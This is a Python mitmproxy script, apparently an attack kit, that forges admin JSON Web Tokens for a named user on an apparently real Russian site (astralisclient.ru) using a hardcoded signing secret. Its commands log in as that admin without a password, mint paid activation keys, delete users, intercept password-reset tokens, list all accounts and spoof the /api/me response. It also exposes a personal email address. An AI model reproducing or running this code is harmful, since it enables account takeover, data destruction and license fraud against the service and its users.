# admin_kit.py
import json
import uuid
import time
from mitmproxy import http

from webtools.proxy_core import USER_INJECTIONS


# -------- API#1-утилиты --------
def api_call(flow, method, path, body=None):
    """Формирует внутренний запрос к API (через прокси)"""
    flow.request.method = method
    flow.request.path = path
    if body:
        flow.request.text = json.dumps(body)
        flow.request.headers["content-type"] = "application/json"
    flow.request.headers["authorization"] = f"Bearer {build_xoady_token()}"

def build_xoady_token():
    import jwt
    payload = {"id": 2, "username": "Xoady", "role": "ADMIN", "iat": int(time.time())}
    return jwt.encode(payload, "astralis_super_secret_key_999", algorithm="HS256")

# -------- Команды --------
def cmd_login_xoady(flow):
    """Войти как Xoady без пароля"""
    flow.response = http.Response.make(
        200,
        json.dumps({"id": 2, "username": "Xoady", "email": "matvey.cherkashyn@gmail.com", "role": "ADMIN"}),
        {"Content-Type": "application/json", "Set-Cookie": f"auth_token={build_xoady_token()}; Path=/; Max-Age=604800"}
    )

def cmd_create_key(flow, days=30, lvl="VIP"):
    """Создать ключ активации"""
    key = f"AST-{uuid.uuid4().hex[:16].upper()}"
    body = {"key": key, "days": days, "level": lvl}
    api_call(flow, "POST", "/api/admin/keys", body)
    return key

def cmd_del_user(flow, uid):
    """Удалить юзера по ID"""
    api_call(flow, "DELETE", f"/api/admin/users/{uid}")

def cmd_reset_pwd(flow, email):
    """Сбросить пароль (перехватываем токен)"""
    api_call(flow, "POST", "/api/auth/reset-password", {"email": email})
    # токен будет в flow.response.text ниже

def cmd_list_users(flow):
    """Список всех юзеров"""
    api_call(flow, "GET", "/api/admin/users")

def cmd_steal_cookie(flow, uid):
    """Подменить /api/me на нужного юзера"""
    USER_INJECTIONS["https://astralisclient.ru/api/me"] = json.dumps({
        "id": uid, "username": "Xoady", "role": "ADMIN",
        "email": "matvey.cherkashyn@gmail.com", "subscription": "active"
    })

